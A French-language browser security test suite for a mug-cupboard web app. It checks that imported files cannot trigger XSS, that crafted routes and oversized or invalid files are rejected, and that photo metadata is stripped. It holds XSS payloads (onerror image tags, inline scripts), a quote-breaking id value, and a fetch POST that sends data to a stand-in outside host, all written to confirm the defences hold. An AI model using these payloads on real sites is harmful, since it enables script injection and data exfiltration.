import test, { after, before } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { servir, lancer, ouvrir, lire, taper, ajouterPhotos } from './aides.js';
import { tasse, etat } from '../unit/aides.js';

let site, nav;
before(async () => { site = await servir(); nav = await lancer(); });
after(async () => { await nav.close(); site.fermer(); });
const PIEGE = '<img src=x onerror="window.pirate=1"><script>window.pirate=1</script>';
const fichier = (o) => ({ name: 'x.txt', mimeType: 'text/plain', buffer: Buffer.from(typeof o === 'string' ? o : JSON.stringify(o)) });
const base = (plus = {}) => ({ format: 'placard', version: 1, exporteLe: '2027-02-14', avecHistorique: true, motAccueil: '', sorties: [], refus: [],
  tasses: [{ id: 'a', nom: 'A', photo: null, presences: [{ debut: '2027-01-01', fin: null }], gardeeLe: null }], ...plus });

test('un fichier piégé n’exécute rien, sur aucun écran', async () => {
  const page = await ouvrir(nav, `${site.url}#reglages`);
  const id = '"><img src=x onerror=window.pirate=1>';
  await page.getByLabel('Choisir un fichier').setInputFiles(fichier(base({ motAccueil: PIEGE,
    tasses: [{ id, nom: PIEGE, photo: null, presences: [{ debut: '2027-01-01', fin: null }], gardeeLe: null }], sorties: [{ id: 's', tasseId: id, jour: '2027-06-29' }] })));
  await page.locator('.bienvenue').waitFor();
  await taper(page.getByRole('button', { name: 'Ouvrir le placard' }));
  for (const v of ['placard', 'stats', 'tri', `tasse/${encodeURIComponent(id)}`, 'reglages']) { await page.goto(`${site.url}#${v}`); await page.waitForTimeout(80); }
  assert.equal(await page.evaluate(() => window.pirate), undefined);
  assert.equal(await page.locator('img[src="x"], main script').count(), 0);
});
test('même injecté, un script en ligne ou un envoi vers l’extérieur est bloqué', async () => {
  const page = await ouvrir(nav, site.url, { etat: etat({ tasses: [tasse('a')] }) });
  const r = await page.evaluate(async () => {
    const d = document.createElement('div'); d.innerHTML = '<img src=x onerror="window.pirate=1">'; document.body.append(d);
    const s = document.createElement('script'); s.textContent = 'window.pirate=2'; document.body.append(s);
    let bloque = false;
    document.addEventListener('securitypolicyviolation', (e) => { if (e.effectiveDirective === 'connect-src') bloque = true; });
    await fetch('https://ailleurs.invalid/vol', { method: 'POST', mode: 'no-cors', body: 'x' }).catch(() => {});
    await new Promise((ok) => setTimeout(ok, 200));
    return [window.pirate, bloque];
  });
  assert.deepEqual(r, [undefined, true]);
});
test('la politique de sécurité ne gêne aucun écran', async () => {
  const page = await ouvrir(nav, site.url, { etat: etat({ tasses: [tasse('a')], sorties: [{ id: 's', tasseId: 'a', jour: '2027-06-29' }] }) });
  const refus = [];
  page.on('console', (m) => { if (/Content Security Policy/.test(m.text())) refus.push(m.text()); });
  for (const v of ['ajout', 'stats', 'tri', 'tasse/a', 'reglages', 'placard']) { await page.goto(`${site.url}#${v}`); await page.waitForTimeout(80); }
  await page.goto(`${site.url}#stats`);
  assert.ok((await page.locator('.barre').nth(1).boundingBox()).height > 50, 'la barre du mardi est visible');
  assert.deepEqual(refus, []);
});
test('une adresse bricolée ramène au placard', async () => {
  for (const h of ['constructor', '__proto__', 'toString/x', '%E0%A4%A', 'tasse/__proto__']) {
    const page = await ouvrir(nav, site.url, { etat: etat({ tasses: [tasse('a')] }) });
    await page.goto(`${site.url}#${h}`);
    await page.locator('.compteur').waitFor({ timeout: 3000 });
    assert.deepEqual(page.erreurs, [], h);
    await page.context().close();
  }
});
test('dates impossibles et fichier démesuré sont refusés', async () => {
  const page = await ouvrir(nav, `${site.url}#reglages`, { etat: etat({ tasses: [tasse('garde')] }) });
  const mauvais = [base({ exporteLe: '2027-02-31' }), base({ sorties: [{ id: 's', tasseId: 'a', jour: '2027-02-31' }] })];
  for (const m of mauvais) {
    await page.getByLabel('Choisir un fichier').setInputFiles(fichier(m));
    const non = page.getByText('n’est pas une sauvegarde').or(page.getByText('trop gros'));
    await non.waitFor({ timeout: 5000 });
    await page.clock.fastForward(8100);
    await non.waitFor({ state: 'hidden' });
  }
  await page.getByLabel('Choisir un fichier').evaluate((champ) => {
    const d = new DataTransfer(); d.items.add(new File([new Uint8Array(101 * 1024 * 1024)], 'gros.txt', { type: 'text/plain' }));
    champ.files = d.files; champ.dispatchEvent(new Event('change'));
  });
  await page.getByText('trop gros').waitFor({ timeout: 5000 });
  assert.equal((await lire(page)).tasses[0].id, 'garde');
});
test('la position GPS et la marque du téléphone ne restent pas dans la photo', async () => {
  const page = await ouvrir(nav, `${site.url}#ajout`);
  await ajouterPhotos(page, 'Choisir des photos', fileURLToPath(new URL('./images/gps.jpg', import.meta.url)));
  await page.locator('.brouillon img').waitFor();
  await taper(page.getByRole('button', { name: 'Ranger dans le placard' }));
  await page.locator('.compteur').waitFor();
  const octets = await page.evaluate(async () => { const e = await (await import('./js/stockage.js')).lireEtat('2000-01-01'); return [...new Uint8Array(await e.tasses[0].photo.arrayBuffer())]; });
  const t = Buffer.from(octets).toString('latin1');
  assert.ok(!t.includes('Exif') && !t.includes('MarqueSecrete'));
});
